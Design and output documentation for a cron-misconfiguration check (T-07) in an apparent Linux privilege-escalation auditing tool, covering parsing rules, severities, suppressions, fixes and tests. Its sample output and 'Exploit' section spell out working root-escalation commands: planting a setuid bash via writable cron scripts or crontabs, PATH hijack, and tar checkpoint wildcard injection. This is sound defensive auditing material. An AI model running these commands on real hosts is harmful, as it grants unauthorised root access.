# T-07 — Writable crontab entries and scripts

ATT&CK: T1053.003. Package: `checks/pkg/crontab`.

## What it looks for

Four job sources are read (`cron.go`):

| Source | Format | Runs as |
|---|---|---|
| `/etc/crontab` (`systemFiles`) | 6 fields + user column | the user in the 6th column |
| `/etc/cron.d/*` (`systemDirs`) | 6 fields + user column | the user in the 6th column |
| `/var/spool/cron/crontabs/<user>` (Debian, Ubuntu, Kali), `/var/spool/cron/tabs/<user>` (SUSE, openSUSE) and `/var/spool/cron/<user>` (RHEL, CentOS, Fedora) (`spoolDirs`) | no user column | `<user>`, the file name |
| `/etc/cron.{hourly,daily,weekly,monthly}` (`runPartsDirs`) | executable scripts | root, via run-parts |

`parseLines` splits on whitespace runs (`strings.Fields`), so aligned columns and
tabs parse; `@reboot`/`@daily` lines are accepted; comments and `NAME=value`
environment lines are skipped, and a `PATH=` line is remembered and attached to
every job that follows it (`job.envPath`).

All three spool layouts are scanned on every host; a layout that does not exist is
skipped silently. `/var/spool/cron` is normally `0700 root`, so spool crontabs are
only visible to a root scan.

For each parsed job the check emits up to five kinds of finding:

1. **The crontab file itself is writable** (`systemCrontab`, `spoolCrontabs`) —
   `t.Writable` for `/etc/crontab` and `/etc/cron.d/*` (victim root), and
   `t.WritableFor(..., <user>, ...)` for a spool crontab (victim = the file's user).
2. **A file the job executes is writable** (`jobFindings` over `commandTargets`).
   `commandTargets` splits the line on `;`, `&&`, `||`, `|`, strips redirections and
   their targets (`stripRedirects`), strips leading wrapper programs and their
   options/operands (`stripWrappers`: `timeout`, `flock`, `nice`, `ionice`, `nohup`,
   `setsid`, `stdbuf`, `time`, `env`, `sudo`, `doas`), and returns the resulting
   program — plus, when that program is an interpreter (`sh`, `bash`, `python*`,
   `perl`, `ruby`, `php`, `node`, `awk`, …), the first absolute operand, i.e. the
   script it runs (`interpreterScript`, which returns nothing after `-c`/`-e`).
3. **The executed file is not writable but its directory is** (`dirReplaceable`, via
   the shared `probe.Target.ReplaceableFor`) — the attacker renames the root-owned
   script aside and drops in their own. In a non-sticky directory the writers come from
   `t.Writers` (world, group with a non-root member, or a non-root, non-victim owner).
   In a **sticky** directory only a non-root, non-victim **owner** of the directory can
   do this, so that is the only writer reported. Suppressed when finding 2 already
   fired for that file.
4. **A bare (relative) command resolved through a writable PATH entry**
   (`pathHijackFindings`) — only when the crontab set its own `PATH=`, and only for
   the directories that `PATH` adds beyond the default search path.
5. **Wildcard/argument injection** (`wildcardFinding`) — a job that runs `tar`,
   `rsync`, `zip`, `7z`, `7za`, `chown` or `chmod` over an unquoted *leading* glob in
   a directory the attacker can write. Every tool+glob segment on the line is
   examined in order (with `cd` tracking the working directory); a segment whose
   directory is missing or not writable is skipped and the next one is checked. The
   first exploitable segment produces the job's single wildcard finding.

**One hop into a called script** (`nestedFindings`). When a job runs an absolute
shell script that the attacker *cannot* write, the script is read (first
`maxNestedLines` = 200 lines) and its command lines are re-run through the
PATH-hijack and wildcard checks, with the job's `PATH` plus any `PATH=`/`export PATH=`
the script sets itself. "Shell script" means a `.sh` name or a `#!` line naming
`sh`/`bash`/`dash`/`ash`/`ksh`/`zsh` (`isShellScript`). Only one hop: a script called
by that script is not followed, and a binary target is not parsed.

**Run-as victim rules.** `/etc/crontab` and `/etc/cron.d` jobs run as the user named
in the 6th column; a spool job runs as the user its file is named after; a run-parts
script runs as root. Every finding carries `Gains = <that user>`, so a
script in `alice`'s crontab writable by `bob` reports `bob -> alice`, not root.
Writability is always resolved with the membership- and mount-aware `t.Writable` /
`t.WritableFor` / `t.Writers`.

Findings are sorted by path then evidence and passed through `probe.Dedupe`
(key: path + evidence).

## Severity

Every T-07 finding except the wildcard one leaves `Finding.Sev` unset, so
`probe.Finding.Severity()` computes it: there are no GTFOBins capabilities and the
`Actor` is always set, so the result is **CRITICAL** when the job runs as root and
**HIGH** when it runs as any other user.

The wildcard finding sets `Sev: probe.SevHigh` explicitly (`cron.go`, `wildcardFinding`)
— the attack is conditional on being able to create files with chosen names, so it is
**HIGH** even when the job runs as root.

## Not reported

| Suppression | Where |
|---|---|
| Paths under `/dev/`, `/proc/`, `/sys/` (e.g. `> /dev/null`) | `isVirtualPath` |
| Redirection operators and their targets (`>> /var/log/job.log`, `2>&1`) | `stripRedirects` |
| Data operands and option values (a backup's output file, a config the job reads) | `commandTargets` returns only the program and an interpreter's script |
| Non-regular files (directories, devices, sockets, dangling symlinks) | `t.StatFile` returns `ok=false` |
| A **sticky** parent directory owned by root or by the job's user (`/tmp`, `1777 root:root`) for the replaceable-script finding | `ReplaceableFor` |
| The parent-directory finding when the file itself is already writable | `jobFindings` (`continue` after finding 2) |
| Following a script that is itself attacker-writable (it is reported directly) | `nestedFindings` |
| Relative commands when the crontab sets no `PATH=` (that is T-16's default-path job) | `pathHijackFindings` |
| The default search dirs `/usr/local/sbin`, `/usr/local/bin`, `/usr/sbin`, `/usr/bin`, `/sbin`, `/bin` inside a custom `PATH` | `systemPathDirs` |
| Shell builtins (`cd`, `echo`, `test`, `[`, `true`, `false`, `:`, `read`), inline `VAR=` assignments, and tokens that are not plausible program names | `shellBuiltins`, `plausibleCommandName` |
| Globs that cannot inject an option: quoted (`'*'`) or with a literal prefix (`foo*`, `/var/www/*`) | `firstValueCharIsUnquotedGlob` |
| A wildcard whose expansion directory is not attacker-writable | `wildcardFinding` |
| Tools that do not read filenames as options (`rm`, `cp`, …) | `wildcardTools` |
| `/etc/cron.d` names this host's cron ignores: leading `.`/`#`, trailing `~` everywhere; **any** dot on Debian (detected by `/etc/debian_version`); `.rpmsave`/`.rpmorig`/`.rpmnew` elsewhere | `cronSkipsName` |
| run-parts names this host ignores: leading `.` everywhere; any non-`[A-Za-z0-9_-]` character on Debian; trailing `~`/`,` and `.cfsaved`/`.rpmsave`/`.rpmorig`/`.rpmnew`/`.swp`/`,v` elsewhere (note: a leading `#` **is** run by RHEL run-parts, so it is reported) | `runPartsSkipsName` |
| Directory entries in the spool directories (so the Debian `crontabs/` and SUSE `tabs/` subdirectories are not read as crontabs when `/var/spool/cron` is listed, and no crontab is scanned twice) | `spoolCrontabs` |
| Group-write where the group is `root`, the victim's own group, an admin group (`sudo`, `wheel`, `admin`, `root`) or a group with no non-root member | `probe.Target.Writers` / `GroupConfersAccess` |
| Any writable mode on a read-only mount | `probe.Target.Writers` (`MountOf(...).ReadOnly()`) |
| **A writable `/etc/crontab` or `/etc/cron.d/*` file, and its jobs, when the file is not owned by root or is group-/world-writable** — cron refuses it (`WRONG FILE OWNER` / `INSECURE MODE` / `BAD FILE MODE`) and never runs it, so neither the file-write nor its jobs are a path (`systemCrontab`, `probe.TrustRootOnly`). The scripts a *trusted* crontab's jobs run are still checked. | VM-verified (Ubuntu, CentOS, Kali, AlmaLinux) |
| **A group- or world-writable per-user spool crontab, and its jobs** — cron requires mode `0600` and skips anything looser, so a non-owner can never write a spool crontab that runs (`spoolCrontabs`, `mode & 0o022`). | same |

## Expected output

Rendering is `probe.Finding.String()` per finding under the runner's `[+]` header;
colour is stripped here and in the report file.

### (a1) A root cron job runs a world-writable script

Input — `/etc/cron.d/backup` (`0644 root:root`) containing
`*/5 * * * * root    /opt/backup.sh`, with `/opt/backup.sh` mode `0777 root:root` in a
non-writable `/opt`:

```text
[+] T-07 - Writable crontab entries and scripts
[!] /opt/backup.sh is writable by any user on the system (0777 root:root)
      severity: CRITICAL
      effect: is run by a cron job as root (/etc/cron.d/backup)
      who:    any user on the system -> root
      abuse:  echo 'cp /bin/bash /tmp/rb; chmod +s /tmp/rb' >> /opt/backup.sh   # runs as root
```

Summary line and confirmed-findings block:

```text
true   T-07   Writable crontab entries and scripts
```

```text
  T-07 /opt/backup.sh is writable by any user on the system (0777 root:root) -> is run by a cron job as root (/etc/cron.d/backup)
  T-07 severity: CRITICAL
  T-07 who:     any user on the system -> root
  T-07 abuse:   echo 'cp /bin/bash /tmp/rb; chmod +s /tmp/rb' >> /opt/backup.sh   # runs as root
       see docs/T-07-writable-cron.md
```

### (a2) The script is root-owned but its directory is writable

Input — `/etc/cron.d/dirjob` containing `* * * * * root /opt/pub/backup.sh`, with
`/opt/pub/backup.sh` at `0755 root:root` inside `/opt/pub` at `0777 root:root`
(not sticky):

```text
[+] T-07 - Writable crontab entries and scripts
[!] /opt/pub/backup.sh sits in directory /opt/pub writable by any user on the system (0777 root:root)
      severity: CRITICAL
      effect: replace the script via its writable directory (it is run by a cron job as root via /etc/cron.d/dirjob)
      who:    any user on the system -> root
      abuse:  mv /opt/pub/backup.sh /opt/pub/backup.sh.orig; printf '#!/bin/sh\ncp /bin/bash /tmp/rb; chmod +s /tmp/rb\n' > /opt/pub/backup.sh; chmod +x /opt/pub/backup.sh   # runs as root
```

(The `\n` sequences are printed literally — the command is a `printf` format string.)

If `/opt/pub` is instead a sticky directory owned by an ordinary account (e.g. `1777
alice:alice`), the evidence reads `writable by its owner alice` and the `who:` line is
`its owner alice -> root`.

```text
true   T-07   Writable crontab entries and scripts
```

```text
  T-07 /opt/pub/backup.sh sits in directory /opt/pub writable by any user on the system (0777 root:root) -> replace the script via its writable directory (it is run by a cron job as root via /etc/cron.d/dirjob)
  T-07 severity: CRITICAL
  T-07 who:     any user on the system -> root
  T-07 abuse:   mv /opt/pub/backup.sh /opt/pub/backup.sh.orig; printf '#!/bin/sh\ncp /bin/bash /tmp/rb; chmod +s /tmp/rb\n' > /opt/pub/backup.sh; chmod +x /opt/pub/backup.sh   # runs as root
       see docs/T-07-writable-cron.md
```

### (a3) Wildcard (argument) injection

Input — `/etc/cron.d/backup` containing
`0 2 * * * root cd /var/www && tar czf /root/bak.tgz *`, with `/var/www` at
`0777 root:root`:

```text
[+] T-07 - Writable crontab entries and scripts
[!] /etc/cron.d/backup cron job as root runs 'tar' over an unquoted leading wildcard in /var/www (writable by any user on the system, 0777 root:root): cd /var/www && tar czf /root/bak.tgz *
      severity: HIGH
      effect: craft filenames that tar reads as options (argument injection) -> run a command as root
      who:    any user on the system -> root
      abuse:  touch -- ./--checkpoint=1 './--checkpoint-action=exec=sh pwn.sh'; echo 'cp /bin/bash /tmp/rb; chmod +s /tmp/rb' > pwn.sh   # in /var/www; runs as root
```

```text
true   T-07   Writable crontab entries and scripts
```

```text
  T-07 /etc/cron.d/backup cron job as root runs 'tar' over an unquoted leading wildcard in /var/www (writable by any user on the system, 0777 root:root): cd /var/www && tar czf /root/bak.tgz * -> craft filenames that tar reads as options (argument injection) -> run a command as root
  T-07 severity: HIGH
  T-07 who:     any user on the system -> root
  T-07 abuse:   touch -- ./--checkpoint=1 './--checkpoint-action=exec=sh pwn.sh'; echo 'cp /bin/bash /tmp/rb; chmod +s /tmp/rb' > pwn.sh   # in /var/www; runs as root
       see docs/T-07-writable-cron.md
```

For a non-`tar` tool the `abuse:` line is descriptive instead, e.g.
`create files named like '-e / --rsync-path' in /var/www so rsync reads them as options; runs as root`.

### The other two finding shapes

Same block layout, different evidence/effect:

- **Writable crontab file** — `[!] /etc/crontab is writable by any user on the system (0666 root:root)`,
  `effect: add a cron job that runs as root`,
  `abuse:  echo '* * * * * root cp /bin/bash /tmp/rb; chmod +s /tmp/rb' >> /etc/crontab`, severity CRITICAL.
  A spool crontab uses `effect: add a cron job that runs as <user>` and the
  user-format exploit line (`echo '* * * * * cp …' >> /var/spool/cron/crontabs/<user>`,
  or the `tabs/<user>` / `<user>` path on SUSE / RHEL), severity HIGH for a non-root user.
- **PATH hijack** (direct, or one hop inside a followed script) — for
  `PATH=/home/alice/bin:/usr/bin` + `* * * * * root /opt/scripts/collect.sh` where
  `collect.sh` calls bare `tar` and `/home/alice/bin` is `0755 alice:alice`:
  `[!] /etc/cron.d/logcollect -> /opt/scripts/collect.sh cron job as root runs relative command 'tar' with PATH entry /home/alice/bin writable by its owner alice (0755 alice:alice)`,
  `effect: plant 'tar' in /home/alice/bin so cron resolves and runs it as root`,
  `abuse:  printf '#!/bin/sh\ncp /bin/bash /tmp/rb; chmod +s /tmp/rb\n' > /home/alice/bin/tar; chmod +x /home/alice/bin/tar   # runs as root`,
  severity CRITICAL. For a direct (non-nested) hijack the `Path` is just the crontab
  file, with no ` -> <script>` suffix.

### (b) Clean host

Nothing is writable: the check prints only its header, and the summary records
`false`. `Reason` is `Not exploitable`, so there is no "Confirmed findings" entry.

```text
[+] T-07 - Writable crontab entries and scripts
```

```text
false  T-07   Writable crontab entries and scripts
```

### (c) Error / unavailable

**T-07 never returns `probe.Unavailable`.** `scan` reads directories through
`t.Entries` (nil on error) and files through `t.Read` (ignoring the error), so an
unreadable spool or cron.d yields no finding rather than an error. The only way the
summary shows `error` for T-07 is a panic, which the runner converts:

```text
[error] could not complete: the check panicked: <panic value>
```

```text
error  T-07   Writable crontab entries and scripts
```

## Confirm by hand

```sh
cat /etc/crontab; ls -l /etc/cron.d/ /etc/cron.{hourly,daily,weekly,monthly}/
for f in /var/spool/cron/crontabs/* /var/spool/cron/tabs/* /var/spool/cron/*; do [ -f "$f" ] && ls -l "$f"; done
ls -ld /opt/backup.sh /opt            # the reported target and its directory
ls -ld $(grep -s '^PATH=' /etc/cron.d/* | cut -d= -f2- | tr ':' ' ')
grep -s debian_version /etc/debian_version   # which cron.d naming rule applies
```

A spool crontab that is group- or world-writable is refused by cron itself
("BAD FILE MODE"), so confirm with `crontab -l -u <user>` as well as `ls -l`.

## Exploit

The exact command strings the check prints:

- writable executed script: `echo 'cp /bin/bash /tmp/rb; chmod +s /tmp/rb' >> <script>`, then wait for the tick and run `/tmp/rb -p`.
- writable `/etc/crontab` or `/etc/cron.d` file: `echo '* * * * * root cp /bin/bash /tmp/rb; chmod +s /tmp/rb' >> <file>`.
- writable spool crontab: `echo '* * * * * cp /bin/bash /tmp/rb; chmod +s /tmp/rb' >> <file>` (no user column).
- replaceable through its directory: `mv <script> <script>.orig`, then `printf '#!/bin/sh\ncp /bin/bash /tmp/rb; chmod +s /tmp/rb\n' > <script>; chmod +x <script>`.
- PATH hijack: `printf '#!/bin/sh\ncp /bin/bash /tmp/rb; chmod +s /tmp/rb\n' > <dir>/<cmd>; chmod +x <dir>/<cmd>`.
- `tar` wildcard: `touch -- ./--checkpoint=1 './--checkpoint-action=exec=sh pwn.sh'` plus a `pwn.sh` in the glob directory.

## Fix

Make every cron target root-owned and non-writable (`chown root:root`, `chmod 755`),
and the same for the directory that holds it. Keep `/etc/crontab`, `/etc/cron.d/*`
and run-parts scripts at `0644`/`0755 root:root`; keep per-user crontabs at `0600`.
Give a crontab an explicit, fully trusted `PATH=` (`/usr/sbin:/usr/bin:/sbin:/bin`)
and call programs by absolute path inside the scripts it runs. Replace
`tar … *` with `tar … -- .` or `find … -print0 | tar --null -T -`, or run the job in
a directory no unprivileged user can write.

## Known limits

- **One hop only.** A writable helper invoked *by* a followed script is not seen
  (`nestedFindings` does not recurse), and non-shell targets (binaries, Python) are
  not parsed at all.
- **An unreadable spool reads as clean.** `t.Entries` returns nil for both "absent"
  and "permission denied", so a non-root run that cannot list `/var/spool/cron`
  reports `false`, not `error`.
- **One wildcard finding per job.** When several segments on one line are exploitable,
  only the first is reported.
- **`cd` tracking is shell-naive.** Only a literal `cd <dir>` at the start of a
  segment moves the assumed working directory; `pushd`, a variable (`cd $DIR`), a
  subshell or `--directory`/`-C` options are not modelled, so the glob directory can
  be wrong in either direction.
- **No `cron.allow`/`cron.deny`, anacron, or `/etc/cron.d` include semantics**, and
  `%`-escapes (cron's stdin separator) are treated as part of the command.
- **A script in a writable directory is both reported replaceable and followed**, so
  the same job can produce a directory finding and a nested PATH finding.
- **Spool user names are trusted.** Any regular file in `/var/spool/cron` is treated
  as a crontab for an account of that name, even if no such account exists.

## Tests

`cron_test.go` (43 test functions):

| Test | What it pins |
|---|---|
| `TestCleanCronPasses` | stock cron layout reports nothing |
| `TestAlignedRootJobWithWritableScript` | multi-space aligned `root` column parsed; writable target found |
| `TestSingleSpaceAndTabEntries` | single-space and tab-separated layouts both parse |
| `TestRebootEntry` | `@reboot` lines are jobs |
| `TestNonWritableScriptIsClean` | `0755 root:root` target is not a finding |
| `TestUserToUserViaSpoolCrontab` | Debian spool: script writable by bob reports `-> alice` |
| `TestRhelSpoolCrontabWritableScript` | same via `/var/spool/cron/<user>` (no `crontabs` level) |
| `TestDebianSpoolNotReadTwice` | both spool layouts scanned, Debian crontab counted once |
| `TestSuseSpoolCrontabWritableScript` | same via `/var/spool/cron/tabs/<user>` (SUSE) |
| `TestSuseTabsNotReadTwice` | SUSE crontab counted once, not again via `/var/spool/cron` |
| `TestWritableSpoolFileItself` | a `0666` spool crontab is reported as `as alice` |
| `TestOrphanOwnerDoesNotPanic` | target owned by a uid with no passwd entry |
| `TestWritableRunPartsScript` | writable `/etc/cron.daily/backup` |
| `TestDottedRunPartsScriptSkipped` | `backup.dpkg-old` ignored on Debian |
| `TestRunPartsDottedScriptReportedOnCronie` | `backup.sh` reported when not Debian |
| `TestRunPartsDottedScriptIgnoredOnDebian` | control for the above |
| `TestRunPartsSwpSkippedOnCronie` | `.swp` suffix skipped by RHEL run-parts |
| `TestRunPartsHashNameReportedOnCronie` | leading `#` **is** run by RHEL run-parts |
| `TestShellScriptIsNotParsedAsCron` | a shell script in `/etc/cron.d` yields no phantom jobs |
| `TestRedirectToDevNullIsNotAFinding` | `> /dev/null` is not an executed target |
| `TestCronWildcardInjectionFlagged` | `tar` + leading glob in a `0777` dir → HIGH |
| `TestCronWildcardInNonWritableDirNotFlagged` | same job, `0755` dir → clean |
| `TestCronPathPrefixedGlobNotFlagged` | `/var/www/*` is not injectable |
| `TestCronQuotedGlobNotFlagged` | `'*'` is not expanded |
| `TestCronRmWildcardNotFlagged` | `rm` is not an argument-injection tool |
| `TestWildcardSecondSegmentStillChecked` | first glob dir `0755`, second `0777` → reported for the second dir |
| `TestCronDottedNameIgnoredOnDebian` | `/etc/cron.d/backup.disabled` never runs on Debian |
| `TestCronDottedNameReportedOnCronie` | the same file does run on cronie |
| `TestCronTrailingTildeIgnoredEverywhere` | `backup~` ignored on both families |
| `TestCronLiveNameReported` | control: a dotless cron.d name is reported |
| `TestWritableParentDirReplaceableScript` | writable non-sticky dir → CRITICAL replace finding |
| `TestStickyParentDirNotReplaceable` | sticky `1777` dir → clean |
| `TestStickyDirOwnedByUserReplaceable` | sticky dir owned by `alice`, job runs as `bob` → reported as `its owner alice` |
| `TestOwnWritableFileNotAlsoReportedAsDir` | file finding suppresses the dir finding |
| `TestPathHijackViaWritableCustomPathDir` | bare command + writable custom `PATH` dir, `/usr/bin` excluded |
| `TestNestedPathHijackInRootRunScript` | bare `tar` one hop inside a root-run script |
| `TestNestedScriptResetsPathNotFlagged` | script setting a safe `PATH=` suppresses it |
| `TestNestedBinaryTargetNotFollowed` | an ELF target is not parsed |
| `TestWritableScriptNotAlsoFollowed` | a writable script is reported, not followed |
| `TestRelativeCommandWithDefaultPathNotFlagged` | no custom `PATH=` → T-16's job |
| `TestBuiltinWithWritablePathNotFlagged` | `cd` is not PATH-resolved |
| `TestCronRedirectAndDataArgsNotExecutables` | group-writable data operand and redirect target ignored |
| `TestCronWrapperAndInterpreterTargetsStillCaught` | `timeout`/`nice`/`flock`/`env bash`/`sudo -u` targets still found |
